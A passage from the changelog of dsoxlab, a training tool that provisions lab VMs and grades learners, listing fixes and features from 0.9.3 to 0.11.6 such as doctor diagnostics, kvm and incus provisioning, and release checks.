  ever provisioned) instead of raising `ProviderUnresolved`: the `conftest.py`
  of a catalogue then names the missing host, as before.
- **`reset` waits for the machine before replaying the setup on a lab with
  `snapshot_required`.** Returning to the restore point stops the machine and
  starts it again, and `virsh start` returns before sshd listens. `setup.yaml`
  ran right away and failed in `UNREACHABLE` ("Connection refused"), depending
  on timing: the delivery test passed on a branch and failed on `main`.
  `reset` now waits for SSH as `provision` does, and says which host stayed
  silent if it never answers.

## [0.11.6] - 2026-12-02

### Fixed

- **`start` no longer fails on the catalogue baseline for a host the lab does
  not use.** `start` only provisions the hosts of the lab, but the baseline
  (`infra.bootstrap`) ran on the inventory of the whole repository. A host's
  address follows from its position in `meta.yml`, so a declared host that was
  never created was in that inventory: the baseline came out `UNREACHABLE`
  and `start docker-premier-conteneur` stopped at step 3/4 on
  `docker-client.lab`. The baseline now runs only on the hosts this
  provisioning made ready, the same ones it records as served.
- **`destroy --optional-hosts` no longer creates the common hosts that were
  never provisioned** (#407). It removes the optional hosts with an untargeted
  `apply`, and that `apply` still listed every common host: after a `start`
  that only brought up the hosts of one lab, it created the others (three
  machines and 10 GB of RAM on the Kubernetes catalogue). It now keeps only the
  common hosts present in the Terraform state. An unreadable state keeps the
  previous behaviour, because nothing tells what exists.

### Tests

- **The delivery test plays situations, not only commands.** A second common
  host that no lab uses, `start` on an infrastructure that was never
  provisioned, `destroy --optional-hosts` right after it, `run` mounting an
  optional host on an infrastructure already up, the refusals of `use` with
  the context left untouched, a stale context, unknown labs, a broken catalogue
  for `validate-structure`, and the lock held by another command (exit 7).

## [0.11.5] - 2026-12-02

### Fixed

- **A machine's FQDN no longer doubles its domain on `kvm` and `incus`**
  (#413). The `meta.yml` names already carry their domain (`alma-rhcsa-1.lab`),
  and the cloud-init templates added `.lab` again: `hostname -f` answered
  `alma-rhcsa-1.lab.lab`, `/etc/hosts` carried that name, and on AlmaLinux
  `hostname` itself did. The FQDN is now the declared name; `outscale`, which
  passes a short name, still gets `.lab`. Existing machines keep their name
  until they are recreated (`dsoxlab destroy`, then `dsoxlab provision`).
  Measured on 2026-12-02 with Debian 13 and AlmaLinux 10, on kvm and incus.
- **`provision` no longer fails on a `kvm` stack built before a cloud-init
  change.** The pool copy of the cloud-init disk could not be updated
  (`Update Not Supported: storage volumes cannot be updated`), so every
  re-provision exited with 4 after any template change, 0.9.12 included. A
  running machine now keeps the seed it was created with: cloud-init only
  reads it on first boot. Measured on 2026-12-02: exit code 4 before, 0 after,
  on a stack provisioned with 0.11.3.
- **`ansible-galaxy` is also found next to dsoxlab.** `uv tool install
  dsoxlab` only puts `dsoxlab` on the PATH, and 0.11.4 already looked for
  `ansible-playbook` in the tool's environment, but not for `ansible-galaxy`.
  On a machine with no other Ansible, `doctor` marked the catalogue's
  collections as "not measured", and the command it suggested did not exist.
  `doctor` now measures them, and `--fix` and the displayed command use the
  `ansible-galaxy` installed with dsoxlab. Measured on 2026-12-02 on
  Ubuntu 24.04 with no Ansible on the PATH: three missing collections found
  on the Linux catalogue, where 0.11.4 measured nothing.
- **`dsoxlab use` accepts the sections the labs carry, and refuses the ones
  they do not.** It checked the value against the `meta.yml` section ids,
  while `list-labs`, `progress` and `next` filter on the lab's `section`
  (default: `repo.category`) and `level`. In a catalogue whose labs do not
  declare `section`, `dsoxlab use <category>` was refused although it is the
  only value that filters, and a `meta.yml` section id was accepted and
  emptied the catalogue. A level that no lab of the section carries is now
  refused too, with the list of real levels. Found by the delivery test on
  2026-12-02.
- **`next` tells a too narrow context from an empty catalogue.** With an
  active context that no lab matches, it answered "This catalogue contains no
  lab" and sent the learner to `doctor`; it now names the context and
  suggests `dsoxlab use --reset`.
- **`doctor --strict` no longer exits with 10 on every `incus` machine.** The
  disk of the Incus storage pool was never measured, so the resources check
  stayed "not measured" whatever was done. It is now read from `incus storage
  info --bytes`, like the libvirt pool on `kvm`. Measured on 2026-12-02 with
  incus 7.2 (zfs pool): `doctor --strict` exits with 0.
- **A long HOME no longer makes every machine unreachable.** Ansible puts its
  SSH sockets under `~/.ansible/cp`; past about 70 characters of HOME, the
  path exceeds the 107-byte limit of a Unix socket and every host came out
  `UNREACHABLE`, which reads like a network failure. dsoxlab now uses a short
  private directory (`$XDG_RUNTIME_DIR/dsoxlab-cp`) in that case, unless
  `ANSIBLE_SSH_CONTROL_PATH_DIR` or `ANSIBLE_SSH_CONTROL_PATH` is set.
- **`infra origin --json` exits with 1 when it finds nothing**, like the text
  output already did. An automated caller read an empty result as a success.
- **A host that is still booting points to `dsoxlab infra status`.** The
  hint said `dsoxlab status`, which gives the state of a lab, and blamed
  cloud-init even after an `infra stop` then `infra start`, long after
  cloud-init had finished. On incus, where dsoxlab cannot read the machine
  state, it said that no machine held the address, as if it did not exist.

### Added

- **A delivery test, required before every release.**
  `scripts/e2e-livraison.py` installs the wheel the way a learner does (fresh
  HOME, no Ansible on the PATH) and runs every dsoxlab command on a test
  catalogue (`tests_livraison/`), machines included, on kvm and incus. A
  command that no step runs makes it fail. Two locks enforce it: the release
  workflow builds nothing unless the tagged commit carries the green
  `dsoxlab/livraison` status that the test sets, and a local pre-push guard
  (`python3 scripts/garde-tag.py --installer`) refuses a version tag earlier,
  with the command to run. Most of the fixes above come from its first runs.

## [0.11.4] - 2026-12-01

### Fixed

- **`doctor --strict` no longer fails when no provider can run on the
  machine.** On a catalogue that offers only local hypervisors (`kvm`,
  `incus`), on a machine without `/dev/kvm`, `--strict` exited with 9: it
  asked for a provider choice that could not work, for Terraform and for the
  catalogue's Ansible collections, while the catalogue's shell labs were
  playable. The provider and hardware virtualization lines now go under
  "Good to know", and nothing specific to VM labs is required. Measured on
  2026-12-01 in an Incus VM without nested virtualization, on the Kubernetes
  catalogue: exit code 9 before, 0 after. A provider that is already set, by
  the catalogue or by `dsoxlab use --provider`, keeps its required failure.

- **`doctor --fix` no longer installs KVM on a workstation that cannot run
  it.** Without `/dev/kvm` (WSL2, a VM without nested virtualization), the
  diagnostic stopped asking for KVM in 0.11.3, but the `--fix` plan still added
  "Install libvirt and QEMU" and passed the `kvm`, `efi`, `groupes` and `pool`
  components to the workstation playbook. The plan now follows the diagnostic.
  Measured in an Incus VM without vmx, on the Linux catalogue: the plan went
  from 5 steps to 4, and the playbook components from
  `git, kvm, efi, groupes, pool, terraform` to `git, terraform`. A workstation
  with `/dev/kvm` keeps the KVM base in the plan, as before.

- **A lab plays its `setup.yaml` right after `uv tool install dsoxlab`.**
  `ansible-core` is installed in the tool's environment, but uv only exposes the
  `dsoxlab` command, so `ansible-playbook` was not on the PATH. A shell lab with
  a `setup.yaml` then failed at `run`, with a message that spoke of "a vm lab".
  dsoxlab now uses the `ansible-playbook` installed next to it when the PATH has
  none. An `ansible-playbook` found on the PATH still comes first. The message
  now says "a lab". Measured on 2026-12-01 on a fresh Ubuntu 24.04.

## [0.11.3] - 2026-11-27

### Fixed

- **A criterion that could not be evaluated now shows why.** When a test
  fixture failed with a message written by the lab author (`pytest.fail`, or an
  assertion with a message), `check` only displayed "not evaluated: check
  impossible". The message was recorded, then dropped. It now follows the lab's
  feedback policy, like a failed criterion: in full with `full`, first line with
  `first-line`, nothing with `verdict`. The line then reads "not evaluated: the
  test setup failed", with the cause below it. Without an author message,
  nothing changes, and the text of a technical exception is never shown. On
  `terraform-dsoxlab-training`, 63 of 68 blocked attempts had a not-evaluated
  criterion with no cause on screen.
- **`doctor` no longer forces KVM.** A local hypervisor that already works now
  comes before one that must be installed. For KVM, "works" also requires read
  and write access to `/dev/kvm`. When nothing is installed, KVM stays the first
  choice. KVM is skipped on an architecture its images do not serve. Without
  `/dev/kvm` (WSL, a VM without nested virtualization), only a declared remote
  provider is proposed. If there is none, `doctor` makes no recommendation: the
  provider step says why, and the hardware virtualization step becomes required.
  Before, such a machine got 10 steps, including installing libvirt and QEMU for
  nothing; it now gets 4, and `--fix` runs neither step (#411).

## [0.11.2] - 2026-11-24

### Fixed

- **A generated catalog no longer grades the learner's own machine.** The
  `conftest.py` of `dsoxlab new catalog` had no `host` fixture, so a `vm` lab's
  test used testinfra's, which targets the local machine when no host is given.
  `host` is now the lab's target machine; a `shell` lab keeps the local machine.
  Catalogs created earlier must copy the fixture.
- **`new catalog` and `new lab` write English in the base files.** `meta.yml`
  and `lab.yaml` held French text, while the contract puts French in
  `meta.fr.yml` and `lab.fr.yaml`.
- **The help of `hint` and `check` describes the real score.** A hint lowers the
  maximum score, before the share of passed tests is applied; it is not deducted
  from the final score. The calculation does not change.
- The test suite no longer depends on docker being installed, nor on the name of
  the account that runs it.

## [0.11.1] - 2026-11-24

### Fixed

- **A lab's tests and playbooks follow the language the learner chose.** With
  `dsoxlab use --lang fr`, or a French locale, the interface was in French while
  the failure messages of `check` stayed in English: only `DSOXLAB_LANG` set by
  hand reached them. dsoxlab now passes the language it retained, as
  `DSOXLAB_LANG`, to pytest and to the playbooks it runs.
- **`start` judges the prerequisites of the lab it starts, not of the whole
  catalog.** On a fresh clone, the first `shell` lab of a catalog that also has
  `vm` labs was refused for want of an infrastructure provider and of the
  catalog's SSH key, neither of which it uses. Likewise, a lab without
  `runtime.services` no longer requires docker because another lab declares some.
  `doctor` alone still reports on the whole catalog.

## [0.11.0] - 2026-11-21

### Added

- **`infra stop`, `infra pause` and `infra start`: stop a catalog's machines
  without destroying them** (issue #405). dsoxlab could create machines
  (`provision`) and delete them with their disks (`destroy`), but not stop
  them: freeing the host's memory meant a hand-written `virsh` loop, or a
  `destroy` followed by a full `provision`.
  - `infra stop` shuts the guests down cleanly and waits for them (120 s by
    default, `--timeout`). Disks are kept and memory is freed. A machine still
    running after the timeout is reported and the command exits with 1;
    `--force` then cuts its power (`virsh destroy`, `incus stop --force`),
    which deletes nothing.
  - `infra pause` freezes the machines: the CPU is freed, the memory is not.
  - `infra start` starts stopped machines and resumes frozen ones.
  - Only the hosts this `meta.yml` declares (common and optional) and that
    exist are touched, never another machine of the hypervisor. The machines
    are named with `--host` (repeatable, FQDN or short name such as `web` for
    `web.lab`), or all targeted with `--all`: a bare command is refused, since
    shutting the whole fleet down is something you ask for. Running the same
    command twice does nothing more.
  - `kvm` and `incus` only: `outscale` has no local hypervisor and is refused
    with exit code 2. An unreachable hypervisor exits with 1 and is never
    reported as "no machine".

## [0.10.1] - 2026-11-19

### Fixed

- **An Incus VM starts after `doctor --fix`.** The workstation playbook
  installed the `incus` package alone, which runs containers: the first VM
  refused to start ("Neither mkisofs nor genisoimage could be found"), right
  after `doctor` had reported Incus "done, checked again". It now also installs
  `genisoimage`, `qemu-system-x86` and `ovmf`, and the remedy shown names the
  same packages.
  And `doctor` checks the ISO tool as soon as Incus answers, even without a
  catalog: the daemon answered, and nothing saw that no VM could start.
- **Without a catalog, `doctor` prepares the `dsoxlab vm` workstation.** As
  soon as a local hypervisor answers, Terraform and the `Include` line of
  `~/.ssh/config` are required: `doctor --fix` sets them up, instead of letting
  `vm create` find out afterwards that `ssh <name>.lab` will not work.

## [0.10.0] - 2026-11-19

### Added

- **A VM in one command, without a `meta.yml`: `dsoxlab vm`** (#401).
  `dsoxlab vm create essai` creates a VM and returns once it answers over SSH;
  `dsoxlab vm ssh essai` connects to it; `vm list` shows them;
  `vm destroy essai` removes it with everything created for it. No option is
  required (Ubuntu 24.04, 2048 MB, 2 vCPU, 20 GB, on kvm if available, else
  incus), and `--distro`, `--ram`, `--cpu`, `--disk`, `--extra-disk` and
  `--provider` change those values. dsoxlab writes the one-host stack that had
  to be written by hand (`docs/infra-only.md`) itself, under
  `~/.local/share/dsoxlab/vms/<name>/`, picks a free subnet between
  `10.10.100.0/24` and `10.10.199.0/24` (host routes, libvirt and Incus
  networks, stopped ones included), then calls the same `provision`. A name
  already taken, or already carried by a machine of the hypervisor, is refused
  before anything is created. `vm destroy` deletes the VM's files only if the
  destruction succeeded: otherwise that directory stays the only handle on a
  VM left running.

## [0.9.12] - 2026-11-19

### Fixed

- **An Ubuntu machine gets its packages even when `archive.ubuntu.com` stops
  answering.** That server and `security.ubuntu.com` are run by Canonical and
  go down together: on 2026-11-19, twice in the day, they no longer answered
  over HTTP while ping still worked. cloud-init then installed no package, and
  any `setup.yaml` that goes through apt failed on a machine reported ready.
  The Ubuntu cloud-init now tries, from the machine and at first boot,
  `archive.ubuntu.com` then official national mirrors hosted outside
  Canonical (`fr`, `de`, `nl`, `ch`), and points the package and security
  sources to the first one that answers. The chosen mirror is written to
  `/var/lib/dsoxlab/miroir-apt`. If none answers, nothing is changed. Machines
  already provisioned do not change: they must be recreated.

## [0.9.11] - 2026-11-19

### Fixed

- **No grade for a lab that `dsoxlab clean` undid.** `clean` puts the machine
  back in the state the other labs need, and that state can look like the
  solution: on `k8s-installer-kubectl`, it reinstalls the base kubectl, so
  `clean` then `check` gave 83/100 with no work done. `check` and `submit` now
  refuse a cleaned lab (exit code 2) until `dsoxlab run` or `dsoxlab reset`
  starts it again. A lab never cleaned stays gradable.
- **Quitting the pager keeps the page on screen, with a system-wide
  `PAGER=less` too.** 0.9.10 added `-F` and `-X` only when neither
  `DSOXLAB_PAGER` nor `PAGER` was set, and left a user-chosen pager alone. But
  `PAGER=less` is set system-wide on many machines, the one that reported the
  bug included: the page was still cleared on `q`. dsoxlab now adds `-F` and
  `-X` to `less` whatever its origin, unless they are already there, and only
  `DSOXLAB_PAGER`, set on purpose for dsoxlab, is taken as is (#396).

## [0.9.10] - 2026-11-19

### Fixed

- **`dsoxlab course` shows the whole course.** It split the course on its
  headings and served one section at a time: an eleven-section course meant
  running `--next` ten times, while a course made of exercises reads in one
  go, each exercise building on the previous one. The whole course is now the
  default; `--section`, `--next` and `--prev` still serve one section at a
  time and remember the position. `--all` is kept, for scripts (#396).
- **Quitting the pager keeps the page on screen.** `less` showed the course on
  the terminal's alternate screen and cleared it on `q`, so the learner lost
  the command they were about to type. Without `DSOXLAB_PAGER` or `PAGER`,
  dsoxlab now runs `less -RFX`: `-X` leaves what was read in the terminal,
  `-F` returns at once when everything fits on one screen. A pager you chose
  yourself only gets `-R`, as before (#396).

## [0.9.9] - 2026-11-19

### Fixed

- **`doctor --fix` no longer fails on a fresh machine whose APT index is
  empty.** Its playbook was generated from the commands displayed by
  `doctor`, and several of them (`git`, libvirt, OVMF, Incus) ran
  `apt install` without refreshing the index first: on a fresh cloud image or
  a freshly installed WSL, the first installation stopped on "No package
  matching 'git' is available". The workstation is now set up by **one
  static playbook shipped with dsoxlab** (`templates/ansible/poste.yml`),
  written with Ansible's own modules, which refreshes the APT index before
  the first installation and after adding each repository. dsoxlab no longer
  generates any installation command: it only passes the list of components
  and your account to that playbook (brief of PR #392).
- **One `--fix` run is enough.** The libvirt pool, the virtualisation groups
  and the EFI firmware wait for libvirt, so they were not yet "to do" when
  `--fix` started, and a second run was needed. As soon as the playbook runs,
  it now applies the whole profile; since every task is idempotent, what is
  already in place is left unchanged.
- **The playbook output is short.** Ansible's own output no longer scrolls
  by: a progress bar names the current task, and only the tasks that change
  something, or fail with Ansible's message, are printed. A second run on a
  compliant machine prints nothing. Your sudo password is asked once by
  dsoxlab, only when sudo needs one, and handed to Ansible in memory, never
  as an argument or in a file.
- **A machine set up with the 0.9.8 commands is repaired, not blocked.**
  Those commands wrote `/etc/apt/sources.list.d/hashicorp.list` with a key
  piped through `wget` and `gpg --dearmor`. On a machine without `wget` (the
  Debian 13 cloud image), the key file was empty, apt refused the repository
  ("is not signed"), and every later `apt update` failed. The playbook now
  replaces that file with a deb822 `hashicorp.sources` whose key is embedded.
  A repository dsoxlab did not write is never touched.
- **Docker from the distribution is replaced cleanly.** On a machine that had
  Ubuntu's `docker.io`, installing `docker-ce` over it left the old
  `docker.socket` loaded: the new `dockerd` stopped at once ("no sockets
  found via socket activation") and Docker ended up `failed`. As Docker's own
  documentation says, the playbook now removes the distribution packages
  first (`docker.io`, `containerd`, `runc`…, without purging, so images in
  `/var/lib/docker` stay), then restarts the socket and the service.

- **One brief per lab, in `challenge/README.md`, and `scenario.md` leaves the
  contract.** `dsoxlab challenge` only read `challenge/README.md`, which 229
  labs of six catalogs did not have (all 156 Kubernetes labs among them): for
  them, the command printed a warning and nothing else. Reported by a reader
  (blog-roadmap#198). A lab now has a single brief: `challenge/README.md` and
  `README.fr.md` hold the situation, the mission and how to check it, and
  `scenario.md`, which held the situation next to them, is gone.
  `validate-structure` requires `challenge/README.md` and **refuses
  `scenario.md`**; `dsoxlab course` shows the lesson (`README.md`) and
  `dsoxlab challenge` the brief, never both; `dsoxlab new lab` writes the brief in English and French, with
  one graded task matching the generated test. The demonstration lab follows
  the same layout. **Catalogs must migrate**: a lab that still has
  `scenario.md` fails `validate-structure` from this version on.

Tested on Incus VMs, from several starting states: Ubuntu 24.04 (fresh image,
fresh machine, set up with the 0.9.8 commands, with `docker.io` and Incus from
the distribution already there), Debian 13 (fresh machine, set up with the
0.9.8 commands) and AlmaLinux 10 (fresh machine, Incus skipped with a
message). Each time, one `--fix` run installs everything and a second run
changes nothing.

### Added

- **`doctor --fix --all`** installs every supported component: the KVM base,
  Docker and Incus (as `--clients`), plus Terraform, Ansible and its
  collections. `--clients` and `--all` are profiles of `--fix`: used without
  it, they now stop with an error instead of silently doing nothing.

## [0.9.8] - 2026-11-16

### Fixed

- **`infra status` no longer reads a stopped machine as a crash when it is not
  meant to start with the host.** For any stopped domain, it said "the
  template starts it at boot, so it was stopped afterwards (out-of-memory
  killer, qemu crash, manual stop)". That was true before 0.9.5. Since then, a
  machine only starts with the host when `meta.yml` sets
  `infra.autostart: true`; without it, a stopped machine after a host reboot is
  the normal state, and the message sent you looking for a crash that never
  happened. The message now follows `infra.autostart`: without it, it says the
  machine does not start with the host and gives the command that starts it;
  the crash hypothesis stays only when the machine should have started.

## [0.9.7] - 2026-11-16

### Fixed

- **Installing Docker adds your account to the `docker` group, and a refused
  daemon gets a command.** On Pop!_OS 24.04, `doctor --fix --clients`
  installed Docker, then judged its own step failed: the daemon answered
  "permission denied" to an account outside the `docker` group, and the check
  only offered a link, so Docker then vanished from the diagnosis (neither
  installed nor to install). The Docker step now ends with
  `sudo usermod -aG docker $USER`, as Docker's post-installation page says,
  and asks to log in again. A Docker already installed that refuses the
  account gets the same command, or only "log out and back in" when the
  account is already in the group.
- **Installing Incus does the same: `incus-admin` group, then
  `incus admin init --auto`.** Installed alone, Incus refused the account and
  had no storage pool; `--fix` then judged its own step failed and stopped
  before Docker. An Incus that refuses an account already in the group only
  asks to log in again.
- The final `--fix` message no longer names "the kvm and libvirt groups"
  whatever group was added, and `doctor` no longer offers
  `dsoxlab doctor --fix` when the only remaining step is one `--fix` cannot run
  (getting a catalogue).

Tested on a fresh Ubuntu 24.04 VM with an account whose sudo needs a
password, a sudo typed just before in the same terminal, then
`doctor --fix --clients`: one password prompt, Incus and Docker installed and
checked again; after logging in again, `docker ps` and `incus list` answer.

## [0.9.6] - 2026-11-16

### Fixed

- **`doctor --fix` asks for the sudo password when sudo needs one, even right
  after a sudo typed in the same terminal.** To decide whether to pass
  `--ask-become-pass` to `ansible-playbook`, dsoxlab ran `sudo -n true`, which
  also succeeds thanks to the password sudo keeps for a few minutes. The
  playbook then started without asking, and the sudo Ansible runs, which does
  not see that cache, failed: "sudo: a password is required" (reported on
  Pop!_OS 24.04). The probe is now `sudo -n -k true`: `-k` ignores the cached
  password, so only a real passwordless sudo skips the question.
- **Optional steps are numbered after the required ones.** `doctor --fix
  --clients` showed "0. Install Docker".

## [0.9.5] - 2026-11-16

### Added

- **An invitation to the first `push`, shown once per machine.** After the
  first attempt that a `check` or a `submit` records, in a terminal, on a
  catalogue that declares an account (`learning.sync`), dsoxlab says how to
  find the result in My learning on the site: `dsoxlab login` (only when no
  session of that portal is stored), `dsoxlab push`, `dsoxlab push --dry-run`
  to see first what would be sent, and "No result is sent without your
  action". On `submit`, it comes after the submission link. It sends nothing,
  opens no connection, refreshes no token, never shows with `--json` nor
  outside a terminal, and changes neither the verdict nor the exit code. A
  marker under `XDG_STATE_HOME` (`dsoxlab/invitation-push-affichee`) keeps it
  from showing again.

### Fixed

- **`run` refuses a target that was never brought up, and names the command
  that brings it up** (issue #380, blog-roadmap#186). After a `provision`
  limited with `--host`, or one that left machines down for lack of memory,
  `provision` still printed the address of every declared machine, and `run`
  sent Ansible to the empty address of a common machine the lab targets: the
  learner read an SSH error in a task of the lab ("UNREACHABLE … port 22").
  `run` now stops before any playbook, with exit code 2:
  "This lab targets ubuntu-lfcs-1.lab, which is not running … Nothing was
  played", followed by `dsoxlab provision --host ubuntu-lfcs-1.lab`.
  Reproduced on 2026-11-16 on an Ubuntu 24.04 prepared from scratch.

- **kvm provisions again on the RHEL 10 family (AlmaLinux 10)** (issue #381).
  There, `virsh domcapabilities` only lists the Secure Boot firmware
  (`OVMF_CODE.secboot.fd`), although `edk2-ovmf` also installs
  `/usr/share/edk2/ovmf/OVMF_CODE.fd` without it. dsoxlab read only that list,
  so `provision` failed on "no usable EFI firmware" and advised installing a
  package that was already there. When the list holds no firmware without
  Secure Boot, dsoxlab now reads the QEMU firmware descriptors
  (`/etc/qemu/firmware`, then `/usr/share/qemu/firmware`), the format libvirt
  itself reads, and takes the first UEFI x86_64 q35 firmware without Secure
  Boot nor SMM, in `split` mode with an NVRAM template, whose file exists.
  Measured on AlmaLinux 10.2: `provision` now ends in 0.

### Changed

- **`dsoxlab doctor` guides you to the end: every missing step at once, in
  order, each command ready to paste.** Two empty machines measured on
  2026-11-16 (Ubuntu 24.04 and AlmaLinux 10) needed `doctor` to be run again
  after each gesture to discover the next one, and `provision` still failed
  after a green `doctor`. The diagnosis now:
  - prints **numbered steps** in dependency order (git, provider, libvirt,
    groups, pool, EFI firmware, Terraform, Ansible, collections, catalogue
    SSH key, `~/.ssh/config` Include), each command alone on its line instead
    of cut inside a table cell, then « Good to know », what is ready, and the
    single command `dsoxlab doctor --fix`;
  - **hides no check**: without libvirt, the pool, the groups and the firmware
    stay listed, "do step N first"; with no provider chosen, it diagnoses
    with the recommended one (kvm on a Linux exposing `/dev/kvm`) without
    recording it;
  - **checks four new things** that made `provision` or `ssh` fail: the
    catalogue SSH key, the `Include` line of `~/.ssh/config`, the EFI firmware
    (issue #381), and the `kvm`/`libvirt` groups, telling "log in again" apart
    from "join the group";
  - **gives commands, not links**, read from one table per distribution family
    (`/etc/os-release`): git, Terraform and Docker from their official
    repositories, `systemctl enable --now libvirtd` instead of `start`, which
    did not survive a reboot, and no `dnf install incus` on the RHEL family,
    where no base repository has it;
  - with `-v`, shows every check and the warnings on green lines (a Terraform
    older than the latest release).
- **`doctor --fix` shows its plan and asks first.** Nothing runs without
  `[y/N]` or `--yes`; without a terminal and without `--yes`, nothing runs
  (exit 1). Steps without sudo are run by dsoxlab; sudo steps all go through
  one `ansible-playbook --ask-become-pass -c local` run, generated from the
  same table as the display, which asks for the password once; without a
  terminal they are printed to paste. Ansible is installed first
  (`uv tool install ansible-core`). Each step is checked again by a fresh
  diagnosis, and **the first failure stops everything**, naming the remaining
  steps: the old cascade went on, creating a pool without libvirt. Docker and
  Incus, when the catalogue does not need them, only come with `--clients`.
- **A memory too small for the whole catalogue no longer blocks.** It moves
  to « Good to know » with `dsoxlab provision --host <machine>`, and to
  `informational` in `--json`: `doctor --strict` no longer exits 9 for it.
  `start <lab>` still blocks on the memory its own lab needs.
- `doctor --json` gains three fields per check, nothing removed: `commands`
  (the lines to paste), `after` (the check to repair first) and `warning`.
  `fix` no longer carries the commands that need a shell (Terraform, Docker):
  read `commands`. Exit codes are unchanged.
- The installation section of `docs/learner.md` gives the same commands as
  the diagnosis, with `sudo`, for Debian/Ubuntu and the RHEL family; a test
  keeps it word for word in line with the table.

- **Provisioned machines no longer start with the host, unless the catalogue
  asks** (issue #377). The kvm and incus templates set autostart on every
  machine, with no way out: when a training machine rebooted on 2026-11-16,
  the seven VMs of a catalogue came back on their own, five of them stopped on
  purpose, and took 12 GB before anything was asked. The new `infra.autostart`
  key of `meta.yml` (boolean, `false` by default) drives `autostart` of the kvm
  domains and `boot.autostart` of the incus instances. Only the YAML boolean
  `true` turns it on: a string `"true"` leaves it off. The libvirt network
  still starts with the host: it costs no memory, and without it a VM started
  by hand refuses an inactive network. A stack already provisioned takes the
  new value at its next `provision`: on kvm, Terraform sets `autostart` at
  creation only (`lifecycle { ignore_changes }`) and dsoxlab aligns it with
  `virsh autostart` after each apply, because `dmacvicar/libvirt` 0.9.7 fails
  on that update when the domain is running (measured: "Provider produced
  inconsistent result", `.id` 8 -> 9). A `virsh` refusal is shown, not
  swallowed. On incus, the update goes through without restarting the
  instance (measured, same PID).

## [0.9.4] - 2026-11-15

### Added

- **`dsoxlab new catalog` writes the five README badges of the collection.**
  Right under the language line of `README.md` and `README.fr.md`: CI, OpenSSF
  Scorecard, Plumber compliance, SLSA 3 and licence, in the form the catalogs
  already use, with the Plumber and licence labels translated in French. The
  licence badge follows the licence the skeleton writes (CC BY 4.0).
- **`new catalog --github <owner>`**: the GitHub account or organization of the
  repository `<owner>/<id>`. It goes into the badges and into the verification
  commands of `RELEASING.md`, `RELEASING.fr.md` and `attester.yml`. Without it,
  they read `<owner>`, and the command says to replace it. An owner that cannot
  be a GitHub name is refused before anything is written.
- **Two more workflows in the skeleton: `scorecard.yml` and `plumber.yml`**,
  taken from the cloud catalog with their SHA pins and minimal permissions, plus
  the `.plumber.yaml` the Plumber action refuses to run without. Without them the
  Scorecard and Plumber badges stayed empty. Both skip while the repository is
  private. `RELEASING` describes them.

### Fixed

- **The skeleton's `RELEASING` no longer names a real GitHub owner.** Its
  `gh attestation verify`, `cosign verify-blob` and ruleset commands pointed at
  a fixed account: a catalog created by anyone else would have checked its
  releases against someone else's repository. They now use the `--github`
  owner, or `<owner>`.
- **The ruleset proposed by the skeleton's `RELEASING` requires exactly the
  checks the skeleton runs.** It was copied from a sibling catalog and required
  Zizmor, Actionlint, Poutine, CodeQL and others that the skeleton's `ci.yml`
  did not run: applied as is, it blocked every pull request. The skeleton now
  runs those jobs (see Added), and a test checks the required checks against
  the job names of `ci.yml`, both ways.
- **One version of `harden-runner` in the skeleton**: `ci.yml`, `release.yml`
  and `attester.yml` move to v2.22.3, the pin of the two new workflows. A test
  refuses an action pinned to two versions.
- **The skeleton carries the security chain of its sibling catalogs**, taken
  from `applications-ia-dsoxlab-training` (e7db2da), where every job is green.
  `ci.yml` gains the Zizmor, Actionlint, Poutine, Pre-commit parity and CodeQL
  (python and actions) jobs next to `Contract, guardrails and lint`, and the
  ruleset of `RELEASING` requires those seven checks by their exact names. A
  test expands the CodeQL matrix and checks the agreement both ways. The
  skeleton also gets `.github/dependabot.yml` (the common model, `uv` and
  `github-actions`), `.github/codeql/config.yml` (fixtures and solutions left
  out), `.github/CODEOWNERS` (the `--github` owner, or `<owner>`), two issue
  templates and `.poutine.yml`. `SECURITY.md` and `SECURITY.fr.md` follow the
  reference: supported versions, private report through a GitHub advisory of
  `<owner>/<id>`, disclosure timelines, a scope written for any lab catalog,
  and what the repository will never ask. `setup-uv` moves to v10.3.3 in every
  workflow, so each action keeps a single version.

## [0.9.3] - 2026-11-14

### Added

- **A draft state for a lab: `status: draft` in `lab.yaml` (#369).** Optional,
  `published` by default, so no existing catalog changes. A draft lab is left
  out of `list-labs` (shown, marked "draft", with the new `list-labs --drafts`),
  of `next` and `start`, of `course` (unless the new `course <id> --drafts`) and
  of `progress`. Its attempts are neither exported nor pushed, and
  `export --lab <id>` refuses it. `run`, `check`, `submit` and `show` still
  accept it by its id, with a line saying it is a draft. `validate-structure`
  validates it like any other lab, and flags an unknown value, which behaves as
  `published`, as `feedback` does. `scores` is unchanged: it is the local
  history of what was played. `list-labs --json` and `show --json` carry
  `status` for every lab, an additive field. Documented in `docs/contract-v1`,
  `docs/machine-output` and `schemas/lab.schema.json`.
- **A draft state for a catalog: `draft: true` in the packaged manifest.**
  `catalog list` and the welcome screen no longer offer such an entry;
  `catalog list --drafts` shows it, and `catalog add <url>` or `<id>` still
  installs it. `catalog list --json` carries `draft` for every known entry.
  `certificats` goes back to draft until it publishes a lab.

- **`doc_url` and `criteria[].lessons` are translatable in `lab.<lang>.yaml`.**
  A lesson exists in each language of the site at a URL that cannot be derived
  from the other, and a lab had a single `doc_url`: `guide` sent an English
  learner to the French page. `lab.yaml` now carries the English URLs, as it
  carries the English `title`, and `lab.fr.yaml` may give the French ones;
  `guide`, `show` and `list-labs --json` give the URL of the session's language,
  and a translation without them inherits the English ones. `validate-structure`
  checks the form of every URL a translation substitutes, without counting an
  inherited one twice, and `--check-urls` queries translated `doc_url`s too. No
  existing catalog changes: a `lab.yaml` that keeps its French URL behaves as
  before.

### Fixed

- **The engine documentation said two false things.** `lab.<lang>.yaml`
  overrides the `label` of each criterion too, not only `title` and
  `description`; and in `docs/machine-output`, `dsoxlab status` gives the state
  of a lab, while host reachability is `dsoxlab infra status`.

- **`scripts/gen-catalogues.py` refuses a manifest entry that publishes no lab,
  unless it is a draft.** Version 0.9.2 measured `certificats` at zero labs,
  left it out of the README table, and let `catalog list` offer it to learners
  anyway. Such an entry is now a discrepancy (exit 1), with a message that says
  to mark it `draft: true` or remove it. A draft entry is measured, stays out of
  the table even with labs, and is never reported, nor as a forgotten public
  repository.

### Changed

- **`dsoxlab new catalog` links to the engine documentation instead of copying
  it** (#201). The README it wrote carried a copy of the contract and of a
  lab's lifecycle, frozen on the day of `new catalog`; an inventory on
  2026-11-14 found 50 false files in 21 catalogues, most born from that
  skeleton. The section is now "The engine, documented where it lives", with
  links to `contract-v1`, `commands`, `learner` and `catalog-author`. The
  generated CI workflow no longer says `validate-structure` only sees what
  loaded, false since 0.1.97.
- **`validate-structure` reports engine documentation that a catalogue copied
  and that became false** (new family `stale_doc`, #201). It looks for known
